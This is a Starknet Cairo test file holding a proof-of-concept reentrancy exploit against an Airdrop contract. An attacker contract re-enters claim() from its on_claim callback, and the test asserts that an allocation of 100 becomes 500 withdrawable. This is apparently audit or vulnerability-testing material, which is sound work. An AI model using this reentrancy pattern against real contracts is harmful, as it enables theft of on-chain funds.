use app::{IAirdropDispatcher, IAirdropDispatcherTrait};
use snforge_std::{ContractClassTrait, DeclareResultTrait, declare, start_cheat_caller_address, stop_cheat_caller_address};
use starknet::ContractAddress;

#[starknet::interface]
trait IAttack<T> { fn go(ref self: T); }

#[starknet::contract]
mod Reenter {
    use app::{IAirdropDispatcher, IAirdropDispatcherTrait, IClaimReceiver};
    use starknet::storage::{StoragePointerReadAccess, StoragePointerWriteAccess};
    use starknet::get_contract_address;
    #[storage]
    struct Storage { target: starknet::ContractAddress, depth: u8 }
    #[constructor]
    fn constructor(ref self: ContractState, target: starknet::ContractAddress) { self.target.write(target); }
    #[abi(embed_v0)]
    impl R of IClaimReceiver<ContractState> {
        fn on_claim(ref self: ContractState, amount: u128) {
            if self.depth.read() < 4 {
                self.depth.write(self.depth.read() + 1);
                IAirdropDispatcher { contract_address: self.target.read() }.claim();
            }
        }
    }
    #[abi(embed_v0)]
    impl A of super::IAttack<ContractState> {
        fn go(ref self: ContractState) {
            let d = IAirdropDispatcher { contract_address: self.target.read() };
            d.set_receiver(get_contract_address());
            d.claim();
        }
    }
}

#[test]
fn poc_reentrant_claim() {
    let admin: ContractAddress = 0x1.try_into().unwrap();
    let (addr, _) = declare("Airdrop").unwrap().contract_class().deploy(@array![admin.into()]).unwrap();
    let a = IAirdropDispatcher { contract_address: addr };
    let (att, _) = declare("Reenter").unwrap().contract_class().deploy(@array![addr.into()]).unwrap();
    start_cheat_caller_address(addr, admin);
    a.allocate(att, 100);
    stop_cheat_caller_address(addr);
    IAttackDispatcher { contract_address: att }.go();
    assert(a.withdrawable_of(att) == 500, 'no reentry');
}
